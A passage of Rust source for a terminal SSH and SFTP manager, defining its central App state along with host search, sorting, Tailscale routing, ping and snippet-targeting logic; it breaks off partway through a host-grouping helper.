mod dialogs;
mod editor;
mod events;
mod git_ops;
mod hosts;
mod input;
mod modals;
mod mouse;
mod palette_settings;
mod sftp;
mod sftp_state;
mod types;

pub use sftp_state::*;
pub use types::*;

use std::cmp::Reverse;
use std::collections::{BTreeSet, HashMap, HashSet};
use std::io::IsTerminal;
use std::path::{Path, PathBuf};
use std::sync::Arc;
use std::sync::atomic::{AtomicBool, Ordering};
use std::time::{Duration, Instant};

use crossterm::event::{
    KeyCode, KeyEvent, KeyEventKind, KeyModifiers, ModifierKeyCode, MouseButton, MouseEvent,
    MouseEventKind,
};
use fuzzy_matcher::FuzzyMatcher;
use fuzzy_matcher::skim::SkimMatcherV2;
use ratatui::layout::Rect;
use tokio::sync::mpsc::{self, UnboundedReceiver, UnboundedSender};

use crate::actions::registry::evaluate_availability;
use crate::actions::search::{has_whole_word, match_words};
use crate::actions::{ActionAvailability, ActionId, ActionScope, ActionSpec, all_actions};
use crate::config::bookmarks::{Bookmark, BookmarkScope, BookmarkStore};
use crate::config::history::{ConnectionKind, HistoryStore};
use crate::config::settings::{
    CliOverrides, EffectiveSettings, SettingDescriptor, SettingId, SettingKind, SortOrderConfig,
    ValidatedConfig, all_setting_descriptors, resolve_effective, save_config_atomic,
};
use crate::config::state::{LocalState, StatePresence};
use crate::config::{
    self, ForwardKind, ForwardRule, HostDraft, HostGroupBy, SshHost, active_logical_groups, writer,
};
use crate::editor::{
    EditConflict, EditorCommand, EditorTarget, MAX_EDITOR_BYTES, MiniEditor, SyntaxKind,
};
use crate::fsutil::{WriteMode, atomic_write, parent_dir};
use crate::git::{
    self, CompareKind, GitBranchInfo, GitDirtyFile, GitRadar, GitRefDiffSummary, GitRefFileChange,
    GitTagInfo, GitTarget, GitTowerBundle, GitWorktreeInfo, MoreCommits, RefChangesPayload,
    RefComparison, same_commit,
};
use crate::sftp::client::{
    EditSave, PREVIEW_MAX_BYTES, RemoteSftpClient, TransferBatch, remote_dir_sizes,
};
use crate::sftp::diff::{FileDiffState, MAX_DIFF_BYTES};
use crate::sftp::editor::RemoteEditTemp;
use crate::sftp::find::{FindQuery, PanelizedView, local_find, remote_find};
use crate::sftp::sync::{RsyncJob, SyncDirection};
use crate::sftp::sync_run::{self, SshLink, SyncEnd, SyncEvent, SyncPhase, SyncState};
use crate::sftp::transport::SharedConnection;
use crate::sftp::{
    FileEntry, FollowDelta, PreserveAttrs, SftpSort, TransferDirection, TransferOp,
    TransferProgress, effective_entry_size, entry_disk_usage, glob_match, join_remote_path, local,
    parent_remote_path, parse_octal_mode, parse_size_filter_token, sort_entries_with_sizes,
};
use crate::ssh::control_master::{self, ControlMasterManager};
use crate::ssh::keys::{self, SshPublicKey};
use crate::ssh::known_hosts::{self, HostKeyDiagnostic};
use crate::ssh::options::{self, HostKeyIssue, HostKeyPolicy};
use crate::ssh::ping::{self, PingStatus};
use crate::ssh::route::{self, RouteKind, RoutePolicy};
use crate::ssh::snippets::{
    self, FileActionContext, Snippet, SnippetExecStatus, SnippetHostResult, SnippetKind,
    SnippetStore, expand_file_command,
};
use crate::ssh::tailscale::{self, TailscaleDiscovery};
use crate::ssh::tailscale_auth;
use crate::ssh::telemetry::{self, HostTelemetry, TelemetryState};
use crate::ssh::tmux::{self, RemoteTmuxSession};
use crate::ssh::tunnel::{TunnelEntry, TunnelKey, TunnelManager};
use crate::text_encoding::TextEncoding;
use crate::ui::editor_view::EditorLayoutRect;
use crate::ui::git_tower::GitTowerLayoutRect;
use crate::ui::text::from_home;
use crate::ui::theme::ThemeName;

pub struct App {
    pub should_quit: bool,
    pub exit_cd_dir: Option<PathBuf>,
    pub standalone_editor: bool,
    pub standalone_files: bool,
    pub active_tab: ActiveTab,
    pub config_path: PathBuf,
    pub custom_config_arg: Option<PathBuf>,
    pub config_hosts: Vec<SshHost>,
    pub tailscale_peers: Vec<SshHost>,
    pub tailscale_tailnet: Option<String>,
    pub show_all_tailscale: bool,
    pub hosts: Vec<SshHost>,
    pub local_state: LocalState,
    pub state_presence: StatePresence,
    pub settings: EffectiveSettings,
    pub bookmarks: BookmarkStore,
    pub history: HistoryStore,
    pub control_masters: ControlMasterManager,
    pub tailscale_auth_session_id: u64,
    pub tailscale_auth_task: Option<AbortOnDrop>,
    pub skip_next_ts_auth_probe: bool,
    /// Goes on when its window is closed.
    pub sync: Option<SyncState>,
    next_sync: u64,
    pub recent_palette_actions: Vec<ActionId>,
    pub pings: HashMap<String, PingStatus>,
    pub telemetry: HashMap<String, TelemetryState>,
    pub marked_hosts: HashSet<String>,
    pub user_overrides: HashMap<String, String>,
    pub route_cache: HashMap<String, RouteKind>,
    pub cli_route_override: Option<RoutePolicy>,
    pub cli_host_key_override: Option<HostKeyPolicy>,
    pub cli_theme_override: Option<ThemeName>,
    pub session_route_override: Option<RoutePolicy>,
    pub session_host_key_override: Option<HostKeyPolicy>,
    pub session_theme_override: Option<ThemeName>,
    pub session_hide_git: Option<bool>,

    // Hosts tab state
    pub search_query: String,
    pub search_active: bool,
    pub tag_filter: Option<String>,
    pub sort_order: SortOrder,
    pub group_by: HostGroupBy,
    pub show_inspector: bool,
    pub host_selected: usize,
    pub host_inspector_scroll: usize,
    pub host_inspector_alias: Option<String>,

    // SFTP tab state
    pub sftp: SftpState,

    // Tunnels tab state
    pub tunnels: TunnelManager,
    pub tunnel_selected: usize,

    // Snippets tab state
    pub snippets: SnippetStore,
    pub snippet_selected: usize,
    pub snippet_kind_filter: SnippetKindFilter,
    pub snippet_scope: SnippetScope,
    pub snippet_focus: SnippetFocus,
    pub snippet_run_id: u64,
    pub snippet_last_command: Option<String>,
    pub snippet_results: Vec<SnippetHostResult>,
    pub snippet_output_scroll: usize,

    // Overlays & status
    pub modal: Modal,
    /// The keys of the open window, shown over it: the window stays there and keeps receiving
    /// what it is waiting for.
    pub window_help: Option<HelpState>,
    pub git_tower_return: Option<Box<GitTowerState>>,
    pub status: StatusMessage,
    /// How many messages there have been, to tell a new one from an old one.
    pub(super) status_changes: u64,
    pub(super) status_since: Instant,
    pub pending_suspend: Option<PendingSuspend>,
    /// Edited files currently being written to a host.
    pub remote_writes: usize,

    // Mouse hit-testing & double-click tracking
    pub ui_rects: UiRects,
    pub last_click: Option<(Instant, u16, u16)>,
    last_button_click: Option<(Instant, u16, u16)>,

    // Live Shift modifier state (populated when Kitty keyboard protocol is active)
    pub keyboard_enhanced: bool,
    pub shift_held: bool,
    left_shift_held: bool,
    right_shift_held: bool,

    // Async event plumbing
    pub event_tx: UnboundedSender<AppEvent>,
    pub event_rx: UnboundedReceiver<AppEvent>,
    /// Cached `filtered_host_indices()` keyed by a lightweight state fingerprint.
    hosts_filter_cache: std::cell::RefCell<Option<(u64, Vec<usize>)>>,
}

impl RemoteSftpClient {
    /// Mark `event` as coming from this connection.
    fn tag(&self, event: AppEvent) -> AppEvent {
        AppEvent::FromHost {
            connection: self.id,
            alias: self.alias.clone(),
            event: Box::new(event),
        }
    }
}

impl App {
    #[cfg(test)]
    pub fn new(custom_config: Option<PathBuf>) -> anyhow::Result<Self> {
        Self::new_with_local_init(custom_config, true)
    }

    pub fn new_with_local_init(
        custom_config: Option<PathBuf>,
        load_local_files: bool,
    ) -> anyhow::Result<Self> {
        let config_path = custom_config
            .clone()
            .unwrap_or_else(config::default_ssh_config_path);
        let hosts = config::load_hosts(&config_path)?;
        let (local_state, state_presence) = LocalState::load_with_presence();
        let settings = resolve_effective(
            &ValidatedConfig::default(),
            &local_state,
            &state_presence,
            &CliOverrides {
                theme: None,
                route: None,
                host_key: None,
            },
        );
        let bookmarks = BookmarkStore::load();
        let history = HistoryStore::load();
        let snippets = SnippetStore::load();
        let (event_tx, event_rx) = mpsc::unbounded_channel();

        let status_text = if hosts.is_empty() {
            format!(
                "No hosts in {} — press 'h', then 'n' to add one",
                from_home(&config_path)
            )
        } else {
            format!(
                "Loaded {} host(s) from {}",
                hosts.len(),
                from_home(&config_path)
            )
        };

        let mut app = Self {
            should_quit: false,
            exit_cd_dir: None,
            standalone_editor: false,
            standalone_files: false,
            active_tab: ActiveTab::Hosts,
            config_path,
            custom_config_arg: custom_config.clone(),
            config_hosts: hosts.clone(),
            tailscale_peers: Vec::new(),
            tailscale_tailnet: None,
            show_all_tailscale: false,
            hosts,
            local_state,
            state_presence,
            settings,
            bookmarks,
            history,
            control_masters: ControlMasterManager::default(),
            tailscale_auth_session_id: 0,
            tailscale_auth_task: None,
            skip_next_ts_auth_probe: false,
            sync: None,
            next_sync: 1,
            recent_palette_actions: Vec::new(),
            pings: HashMap::new(),
            telemetry: HashMap::new(),
            marked_hosts: HashSet::new(),
            user_overrides: HashMap::new(),
            route_cache: HashMap::new(),
            cli_route_override: None,
            cli_host_key_override: None,
            cli_theme_override: None,
            session_route_override: None,
            session_host_key_override: None,
            session_theme_override: None,
            session_hide_git: None,
            search_query: String::new(),
            search_active: false,
            tag_filter: None,
            sort_order: SortOrder::Alias,
            group_by: HostGroupBy::default(),
            show_inspector: true,
            host_selected: 0,
            host_inspector_scroll: 0,
            host_inspector_alias: None,
            sftp: SftpState::new_with_local_init(load_local_files),
            tunnels: TunnelManager::new(custom_config),
            tunnel_selected: 0,
            snippets,
            snippet_selected: 0,
            snippet_kind_filter: SnippetKindFilter::All,
            snippet_scope: SnippetScope::SelectedHost,
            snippet_focus: SnippetFocus::List,
            snippet_run_id: 0,
            snippet_last_command: None,
            snippet_results: Vec::new(),
            snippet_output_scroll: 0,
            modal: Modal::None,
            window_help: None,
            git_tower_return: None,
            status: StatusMessage {
                level: StatusLevel::Info,
                text: status_text,
            },
            status_changes: 0,
            status_since: Instant::now(),
            pending_suspend: None,
            remote_writes: 0,
            ui_rects: UiRects::default(),
            last_click: None,
            last_button_click: None,
            keyboard_enhanced: false,
            shift_held: false,
            left_shift_held: false,
            right_shift_held: false,
            event_tx,
            event_rx,
            hosts_filter_cache: std::cell::RefCell::new(None),
        };
        app.rebuild_merged_hosts();
        Ok(app)
    }

    /// Apply validated `config.toml` + CLI overrides onto this `App` instance.
    pub fn apply_validated_config(&mut self, cfg: &ValidatedConfig) {
        let cli = CliOverrides {
            theme: self.cli_theme_override,
            route: self.cli_route_override,
            host_key: self.cli_host_key_override,
        };
        let eff = resolve_effective(cfg, &self.local_state, &self.state_presence, &cli);
        self.sort_order = match eff.sort.value {
            SortOrderConfig::Alias => SortOrder::Alias,
            SortOrderConfig::Recent => SortOrder::Recent,
            SortOrderConfig::Latency => SortOrder::Latency,
        };
        self.group_by = eff.group_by.value;
        self.show_inspector = eff.show_inspector.value;
        self.sftp.show_hidden = eff.sftp_show_hidden.value;
        if let Some(dir) = &eff.sftp_default_local_dir.value
            && dir.is_dir()
        {
            self.sftp.local_dir = dir.clone();
        }
        if eff.sftp_local_dual_pane.value {
            if !self.sftp.local_dual_pane {
                self.sftp.local_dual_pane = true;
                if self.sftp.local_loaded {
                    let _ = self.sftp.enable_local_dual_pane();
                }
            }
        } else if self.sftp.local_dual_pane {
            self.sftp.disable_local_dual_pane();
        }
        if self.sftp.local_loaded {
            let _ = self.sftp.refresh_all_local();
        }
        self.settings = eff;
        self.rebuild_merged_hosts();
    }

    /// Populate local file listings if `App` was created lazily for CLI dispatch and is now
    /// entering the interactive TUI.
    pub fn ensure_local_files_loaded(&mut self) {
        if !self.sftp.local_loaded {
            self.sftp.local_loaded = true;
            if self.sftp.local_dual_pane && !self.sftp.right_local_dir.is_dir() {
                self.sftp.right_local_dir = self.sftp.local_dir.clone();
            }
            let _ = self.sftp.refresh_all_local();
        }
    }

    pub fn is_protected_host(&self, host: &SshHost) -> bool {
        self.settings.is_protected_host(host)
    }

    pub fn record_history(
        &mut self,
        alias: &str,
        user: Option<&str>,
        kind: ConnectionKind,
        tmux_session: Option<&str>,
    ) {
        self.history.record(
            self.settings.history_enabled.value,
            self.settings.history_max_entries.value,
            alias,
            user,
            kind,
            tmux_session,
        );
    }

    pub fn host_by_alias(&self, alias: &str) -> Option<&SshHost> {
        self.hosts.iter().find(|h| h.alias == alias)
    }

    fn set_status(&mut self, level: StatusLevel, text: String) {
        self.status_changes += 1;
        self.status_since = Instant::now();
        self.status = StatusMessage { level, text };
    }

    /// Clears a message that there was time to read, once the user goes on with something else:
    /// what happened while they were away is still there when they come back. Errors stay, and so
    /// does what is in progress.
    pub(super) fn drop_status_already_read(&mut self) {
        let text = &self.status.text;
        let in_progress = text.ends_with('…') || text.ends_with("...");
        let to_read = Duration::from_millis(4000 + 50 * text.chars().count() as u64);
        if self.status.level != StatusLevel::Error
            && !in_progress
            && self.status_since.elapsed() > to_read
        {
            self.status.text.clear();
        }
    }

    pub fn set_info(&mut self, msg: impl Into<String>) {
        self.set_status(StatusLevel::Info, msg.into());
    }

    pub fn set_success(&mut self, msg: impl Into<String>) {
        self.set_status(StatusLevel::Success, msg.into());
    }

    pub fn set_error(&mut self, msg: impl Into<String>) {
        self.set_status(StatusLevel::Error, msg.into());
    }

    pub fn is_pinned(&self, host: &SshHost) -> bool {
        host.pinned || self.local_state.pinned.contains(&host.alias)
    }

    pub fn all_tags(&self) -> Vec<String> {
        let mut set = BTreeSet::new();
        for host in &self.hosts {
            for tag in &host.tags {
                set.insert(tag.clone());
            }
        }
        set.into_iter().collect()
    }

    fn hosts_filter_fingerprint(&self) -> u64 {
        use std::collections::hash_map::DefaultHasher;
        use std::hash::{Hash, Hasher};

        let mut h = DefaultHasher::new();
        self.hosts.len().hash(&mut h);
        for host in &self.hosts {
            host.alias.hash(&mut h);
            host.hostname.hash(&mut h);
            host.user.hash(&mut h);
            host.session_user.hash(&mut h);
            host.tags.hash(&mut h);
            host.tailscale
                .as_ref()
                .map(|t| (t.online, t.tailscale_ip.as_deref()))
                .hash(&mut h);
            self.is_pinned(host).hash(&mut h);
            if self.sort_order == SortOrder::Recent {
                self.local_state.last_connected_ts(&host.alias).hash(&mut h);
            }
            if self.sort_order == SortOrder::Latency {
                match self.pings.get(&host.alias) {
                    Some(PingStatus::Online(ms)) => (1u8, *ms).hash(&mut h),
                    Some(PingStatus::OnlineTailscale(ms)) => (2u8, *ms).hash(&mut h),
                    Some(PingStatus::Checking) => (3u8, 0u128).hash(&mut h),
                    Some(PingStatus::Offline(_)) => (4u8, 0u128).hash(&mut h),
                    Some(PingStatus::Unknown) | None => (0u8, 0u128).hash(&mut h),
                }
            }
        }
        self.search_query.hash(&mut h);
        self.tag_filter.hash(&mut h);
        (self.sort_order as u8).hash(&mut h);
        self.group_by.hash(&mut h);
        self.hide_git_hosts().hash(&mut h);
        h.finish()
    }

    pub fn filtered_host_indices(&self) -> Vec<usize> {
        let fp = self.hosts_filter_fingerprint();
        if let Some((cached_fp, ref cached)) = *self.hosts_filter_cache.borrow()
            && cached_fp == fp
        {
            return cached.clone();
        }
        let matcher = SkimMatcherV2::default();
        let parsed = ParsedHostQuery::parse(&self.search_query);
        let explicitly_searching_git = parsed.users.iter().any(|u| u.eq_ignore_ascii_case("git"));

        let mut scored: Vec<(usize, i64)> = self
            .hosts
            .iter()
            .enumerate()
            .filter(|(_, h)| {
                if self.hide_git_hosts() && !explicitly_searching_git && h.is_git_host() {
                    return false;
                }
                match &self.tag_filter {
                    Some(tag) => h.tags.iter().any(|t| t.eq_ignore_ascii_case(tag)),
                    None => true,
                }
            })
            .filter(|(_, h)| parsed.matches_prefixes(h))
            .filter_map(|(idx, h)| {
                if parsed.fuzzy.is_empty() {
                    Some((idx, 0))
                } else {
                    let ts_ip = h
                        .tailscale
                        .as_ref()
                        .and_then(|t| t.tailscale_ip.as_deref())
                        .unwrap_or("");
                    let haystack = format!(
                        "{} {} {} {} {} {}",
                        h.alias,
                        h.hostname.as_deref().unwrap_or(""),
                        h.effective_user().unwrap_or(""),
                        h.tags.join(" "),
                        h.note.as_deref().unwrap_or(""),
                        ts_ip,
                    );
                    matcher
                        .fuzzy_match(&haystack, &parsed.fuzzy)
                        .map(|s| (idx, s))
                }
            })
            .collect();

        let has_fuzzy = !parsed.fuzzy.is_empty();
        scored.sort_by(|&(ai, ascore), &(bi, bscore)| {
            let a = &self.hosts[ai];
            let b = &self.hosts[bi];
            if has_fuzzy {
                return bscore
                    .cmp(&ascore)
                    .then_with(|| self.is_pinned(b).cmp(&self.is_pinned(a)))
                    .then_with(|| a.alias.to_lowercase().cmp(&b.alias.to_lowercase()));
            }
            self.is_pinned(b)
                .cmp(&self.is_pinned(a))
                .then_with(|| match self.sort_order {
                    SortOrder::Alias => a.alias.to_lowercase().cmp(&b.alias.to_lowercase()),
                    SortOrder::Recent => self
                        .local_state
                        .last_connected_ts(&b.alias)
                        .cmp(&self.local_state.last_connected_ts(&a.alias))
                        .then_with(|| a.alias.to_lowercase().cmp(&b.alias.to_lowercase())),
                    SortOrder::Latency => {
                        let rank = |alias: &str| match self.pings.get(alias) {
                            Some(PingStatus::Online(ms) | PingStatus::OnlineTailscale(ms)) => {
                                (0u8, *ms)
                            }
                            Some(PingStatus::Checking) => (1, u128::MAX),
                            Some(PingStatus::Unknown) | None => (2, u128::MAX),
                            Some(PingStatus::Offline(_)) => (3, u128::MAX),
                        };
                        rank(&a.alias)
                            .cmp(&rank(&b.alias))
                            .then_with(|| a.alias.to_lowercase().cmp(&b.alias.to_lowercase()))
                    }
                })
        });

        let base: Vec<usize> = scored.into_iter().map(|(i, _)| i).collect();
        let result = if self.group_by == HostGroupBy::None {
            base
        } else {
            group_indices(&self.hosts, base, self.group_by)
        };
        *self.hosts_filter_cache.borrow_mut() = Some((fp, result.clone()));
        result
    }

    pub fn selected_host(&self) -> Option<&SshHost> {
        let filtered = self.filtered_host_indices();
        let idx = *filtered.get(self.host_selected)?;
        self.hosts.get(idx)
    }

    pub fn clamp_selections(&mut self) {
        let host_len = self.filtered_host_indices().len();
        if self.host_selected >= host_len {
            self.host_selected = host_len.saturating_sub(1);
        }
        let tunnel_len = self.tunnels.entries(&self.hosts).len();
        if self.tunnel_selected >= tunnel_len {
            self.tunnel_selected = tunnel_len.saturating_sub(1);
        }
        let snip_len = self.visible_snippet_indices().len();
        if self.snippet_selected >= snip_len {
            self.snippet_selected = snip_len.saturating_sub(1);
        }
        self.sftp.clamp_selections();
    }

    pub fn visible_snippet_indices(&self) -> Vec<usize> {
        self.snippets
            .snippets
            .iter()
            .enumerate()
            .filter(|(_, s)| self.snippet_kind_filter.matches(s.kind))
            .map(|(i, _)| i)
            .collect()
    }

    pub fn selected_snippet_index(&self) -> Option<usize> {
        let visible = self.visible_snippet_indices();
        visible.get(self.snippet_selected).copied()
    }

    pub fn selected_snippet(&self) -> Option<&Snippet> {
        let idx = self.selected_snippet_index()?;
        self.snippets.snippets.get(idx)
    }

    pub fn filtered_file_actions(&self, state: &FileActionPickerState) -> Vec<usize> {
        let raw_query = state.query.trim();
        let needle = raw_query.strip_prefix('!').unwrap_or(raw_query).trim();
        let matcher = SkimMatcherV2::default();
        let mut scored: Vec<(i64, usize)> = self
            .snippets
            .snippets
            .iter()
            .enumerate()
            .filter(|(_, s)| s.kind.matches_file())
            .filter(|(_, s)| {
                state.show_all_ext
                    || s.ext_filter.trim().is_empty()
                    || s.matches_filename(&state.ctx.primary_name)
                    || state
                        .ctx
                        .files
                        .iter()
                        .any(|p| s.matches_filename(p.rsplit('/').next().unwrap_or(p)))
            })
            .filter_map(|(idx, s)| {
                if needle.is_empty() {
                    // Prefer extension-specific actions over generic ones when query is empty.
                    let bonus = if !s.ext_filter.trim().is_empty()
                        && s.matches_filename(&state.ctx.primary_name)
                    {
                        20
                    } else {
                        0
                    };
                    return Some((bonus, idx));
                }
                let hay = format!("{} {} {}", s.name, s.command, s.description);
                let score = matcher.fuzzy_match(&hay, needle)?;
                Some((score, idx))
            })
            .collect();
        scored.sort_by(|a, b| b.0.cmp(&a.0).then_with(|| a.1.cmp(&b.1)));
        scored.into_iter().map(|(_, i)| i).collect()
    }

    pub fn pane_host_picker_entries(&self, state: &PaneHostPickerState) -> Vec<Option<SshHost>> {
        let q = state.query.trim();
        let matcher = SkimMatcherV2::default();
        let mut out: Vec<Option<SshHost>> = Vec::new();
        if self.sftp.pane_is_remote(state.pane)
            && (q.is_empty() || matcher.fuzzy_match("local filesystem", q).is_some())
        {
            out.push(None);
        }
        let mut scored: Vec<(i64, usize, SshHost)> = self
            .hosts
            .iter()
            .enumerate()
            .filter_map(|(idx, h)| {
                if q.is_empty() {
                    Some((0, idx, h.clone()))
                } else {
                    let hay = format!(
                        "{} {} {} {}",
                        h.alias,
                        h.hostname.as_deref().unwrap_or(""),
                        h.user.as_deref().unwrap_or(""),
                        h.tags.join(" ")
                    );
                    matcher.fuzzy_match(&hay, q).map(|s| (s, idx, h.clone()))
                }
            })
            .collect();
        if !q.is_empty() {
            scored.sort_by(|a, b| b.0.cmp(&a.0).then_with(|| a.1.cmp(&b.1)));
        }
        for (_, _, h) in scored {
            out.push(Some(h));
        }
        out
    }

    pub fn snippet_target_hosts(&self) -> Vec<SshHost> {
        match self.snippet_scope {
            SnippetScope::SelectedHost => self.selected_host().cloned().into_iter().collect(),
            SnippetScope::MarkedHosts => {
                if self.marked_hosts.is_empty() {
                    Vec::new()
                } else {
                    self.hosts
                        .iter()
                        .filter(|h| self.marked_hosts.contains(&h.alias))
                        .cloned()
                        .collect()
                }
            }
            SnippetScope::AllVisible => self
                .filtered_host_indices()
                .into_iter()
                .filter_map(|i| self.hosts.get(i).cloned())
                .collect(),
        }
    }

    pub fn apply_tailscale_discovery(&mut self, discovery: TailscaleDiscovery) {
        match discovery {
            TailscaleDiscovery::Available { tailnet, peers } => {
                let ssh_count = peers
                    .iter()
                    .filter(|p| p.tailscale.as_ref().is_some_and(|t| t.tailscale_ssh))
                    .count();
                self.tailscale_tailnet = tailnet.clone();
                self.tailscale_peers = peers;
                self.route_cache.clear();
                self.rebuild_merged_hosts();
                self.probe_dual_routes();
                if ssh_count > 0 {
                    let net = tailnet.map(|n| format!(" ({n})")).unwrap_or_default();
                    self.set_info(format!(
                        "Loaded {} config + {ssh_count} Tailscale SSH peer(s){net}",
                        self.config_hosts.len()
                    ));
                }
            }
            TailscaleDiscovery::NotRunning(_) | TailscaleDiscovery::NotInstalled => {
                self.tailscale_tailnet = None;
                if !self.tailscale_peers.is_empty() {
                    self.tailscale_peers.clear();
                    self.rebuild_merged_hosts();
                }
            }
        }
    }

    pub fn global_route_policy(&self) -> RoutePolicy {
        self.session_route_override
            .or(self.cli_route_override)
            .unwrap_or(self.settings.route.value)
    }

    pub fn route_policy_for(&self, alias: &str) -> RoutePolicy {
        if let Some(cli) = self.cli_route_override {
            return cli;
        }
        if let Some(host_override) = self.local_state.host_route_policies.get(alias).copied() {
            return host_override;
        }
        self.global_route_policy()
    }

    pub fn host_key_policy(&self) -> HostKeyPolicy {
        self.session_host_key_override
            .or(self.cli_host_key_override)
            .unwrap_or(self.settings.host_key_policy.value)
    }

    pub fn active_theme(&self) -> ThemeName {
        self.session_theme_override
            .or(self.cli_theme_override)
            .unwrap_or(self.settings.theme.value)
    }

    pub fn hide_git_hosts(&self) -> bool {
        self.session_hide_git
            .unwrap_or(self.settings.hide_git.value)
    }

    pub fn hidden_git_host_count(&self) -> usize {
        if !self.hide_git_hosts() {
            return 0;
        }
        self.hosts.iter().filter(|h| h.is_git_host()).count()
    }

    pub fn effective_ssh_target(&self, host: &SshHost) -> route::SshTarget {
        if !route::has_distinct_tailscale_route(host) {
            return route::SshTarget::new(host.ssh_target());
        }
        match self.route_policy_for(&host.alias) {
            RoutePolicy::ForceConfig => route::SshTarget::new(host.ssh_target()),
            RoutePolicy::ForceTailscale => route::tailscale_fallback_target(host)
                .unwrap_or_else(|| route::SshTarget::new(host.ssh_target())),
            RoutePolicy::AutoTsFirst => {
                let ts_online = host.tailscale.as_ref().is_some_and(|t| t.online);
                if ts_online {
                    route::tailscale_fallback_target(host)
                        .unwrap_or_else(|| route::SshTarget::new(host.ssh_target()))
                } else {
                    route::SshTarget::new(host.ssh_target())
                }
            }
            RoutePolicy::AutoLanFirst => {
                if self.route_cache.get(&host.alias) == Some(&RouteKind::TailscaleFallback)
                    && let Some(ts_target) = route::tailscale_fallback_target(host)
                {
                    return ts_target;
                }
                route::SshTarget::new(host.ssh_target())
            }
        }
    }

    pub fn resolve_ssh_target(&self, alias: &str) -> route::SshTarget {
        self.hosts
            .iter()
            .find(|h| h.alias == alias)
            .map(|h| self.effective_ssh_target(h))
            .unwrap_or_else(|| route::SshTarget::new(alias))
    }

    pub fn probe_dual_routes(&self) {
        for host in &self.hosts {
            self.probe_route_for_host(host);
        }
    }

    pub fn probe_route_for_host(&self, host: &SshHost) {
        if !route::has_distinct_tailscale_route(host) {
            return;
        }
        let policy = self.route_policy_for(&host.alias);
        let h = host.clone();
        let alias = host.alias.clone();
        let tx = self.event_tx.clone();
        tokio::spawn(async move {
            let resolved = route::resolve_route_with_policy(&h, policy).await;
            let _ = tx.send(AppEvent::RouteResolved {
                alias,
                kind: resolved.kind,
            });
        });
    }

    pub fn trigger_tailscale_refresh(&self) {
        if !self.settings.tailscale_enabled.value {
            return;
        }
        let tx = self.event_tx.clone();
        tokio::spawn(async move {
            let discovery = tailscale::discover_peers().await;
            let _ = tx.send(AppEvent::TailscaleLoaded(discovery));
        });
    }

    pub fn trigger_auto_ping_if_configured(&mut self) {
        if !self.settings.auto_ping.value {
            return;
        }
        let targets: Vec<SshHost> = self
            .filtered_host_indices()
            .into_iter()
            .filter_map(|i| self.hosts.get(i).cloned())
            .collect();
        for host in targets {
            self.trigger_ping(host);
        }
    }

    pub fn rebuild_merged_hosts(&mut self) {
        let filtered_peers: Vec<SshHost> = if !self.settings.tailscale_enabled.value {
            Vec::new()
        } else if self.settings.tailscale_show_offline.value {
            self.tailscale_peers.clone()
        } else {
            self.tailscale_peers
                .iter()
                .filter(|p| p.tailscale.as_ref().is_none_or(|t| t.online))
                .cloned()
                .collect()
        };
        let mut merged = tailscale::merge_tailscale_peers(
            self.config_hosts.clone(),
            filtered_peers,
            self.show_all_tailscale,
        );
        for host in &mut merged {
            host.session_user = self.user_overrides.get(&host.alias).cloned();
        }
        self.hosts = merged;
        self.clamp_selections();
    }

    pub fn visible_tailscale_count(&self) -> usize {
        self.hosts.iter().filter(|h| h.tailscale.is_some()).count()
    }

    pub fn reload_config(&mut self) {
        match config::load_hosts(&self.config_path) {
            Ok(hosts) => {
                let count = hosts.len();
                self.config_hosts = hosts;
                self.rebuild_merged_hosts();
                self.set_success(format!(
                    "Reloaded {count} SSH config host(s) (+ {} Tailscale)",
                    self.tailscale_peers.len()
                ));
            }
            Err(err) => self.set_error(format!("Reload failed: {err}")),
        }
    }
}

/// Apply an editing key to a one-line text the user is typing.
fn edit_typed_text(text: &mut String, key: KeyEvent) {
    let ctrl = key.modifiers.contains(KeyModifiers::CONTROL);
    match key.code {
        KeyCode::Backspace => {
            text.pop();
        }
        KeyCode::Char('u') if ctrl => text.clear(),
        KeyCode::Char(c) if !ctrl => text.push(c),
        _ => {}
    }
}

/// Up to `max` names, then how many are left out.
fn name_list<'a>(names: impl ExactSizeIterator<Item = &'a str>, max: usize) -> String {
    let total = names.len();
    let mut out = names.take(max).collect::<Vec<_>>().join(", ");
    if total > max {
        out.push_str(&format!(" and {} more", total - max));
    }
    out
}

/// For entries coming from a panelized recursive Find view (where `name` is a relative subpath
/// like `sub/api.conf`), replace `name` with its basename so transfers target a single safe entry
/// inside the destination directory.
fn normalize_panelized_transfer_names(items: &mut [FileEntry]) {
    for item in items {
        if (item.name.contains('/') || item.name.contains('\\'))
            && let Some(base) = item
                .path
                .trim_end_matches('/')
                .rsplit(['/', '\\'])
                .next()
                .filter(|s| !s.is_empty() && *s != "." && *s != "..")
        {
            item.name = base.to_string();
        }
    }
}

/// Tells that links leading back to a directory being copied were left out.
fn loops_note(loops: &[String]) -> String {
    if loops.is_empty() {
        return String::new();
    }
    let names = name_list(loops.iter().map(String::as_str), 3);
    format!(" — skipped, links back to a parent directory: {names}")
}

fn deletion_question(side: &str, targets: &[FileEntry]) -> String {
    if let [entry] = targets {
        let kind = match (entry.is_symlink, entry.is_dir) {
            (true, _) => "symlink (not its target)",
            (false, true) => "directory",
            (false, false) => "file",
        };
        return format!("Permanently delete {side} {kind} '{}'?", entry.name);
    }
    format!(
        "Permanently delete {} {side} items?\n{}",
        targets.len(),
        name_list(targets.iter().map(|e| e.name.as_str()), 6)
    )
}

/// Tell whether a local file still holds `baseline` (`None`: it did not exist).
fn local_edit_conflict(
    path: &Path,
    baseline: Option<&[u8]>,
) -> std::io::Result<Option<EditConflict>> {
    let found = match std::fs::read(path) {
        Ok(bytes) => Some(bytes),
        Err(err) if err.kind() == std::io::ErrorKind::NotFound => None,
        Err(err) => return Err(err),
    };
    Ok((found.as_deref() != baseline).then_some(EditConflict { found }))
}

fn current_os_user() -> Option<String> {
    std::env::var("USER")
        .ok()
        .filter(|s| !s.trim().is_empty())
        .or_else(|| {
            std::env::var("USERNAME")
                .ok()
                .filter(|s| !s.trim().is_empty())
        })
}

/// Reorder host indices so entries sharing the same resolved group key appear contiguously,
/// preserving the first-seen position of each group and relative order within each group.
fn group_indices(hosts: &[SshHost], ordered: Vec<usize>, mode: HostGroupBy) -> Vec<usize> {
    if mode == HostGroupBy::None {
        return ordered;
    }

    let active_logical = if mode == HostGroupBy::Auto {
        active_logical_groups(ordered.iter().filter_map(|&idx| hosts.get(idx)))
    } else {
        HashSet::new()
    };

    let mut group_order: Vec<String> = Vec::new();
    let mut buckets: HashMap<String, Vec<usize>> = HashMap::new();

    for idx in ordered {
        let Some(host) = hosts.get(idx) else {
            continue;
        };
        let Some(group) = host.resolve_group(mode, &active_logical) else {
            continue;
        };
        if !buckets.contains_key(&group.key) {
            group_order.push(group.key.clone());
        }
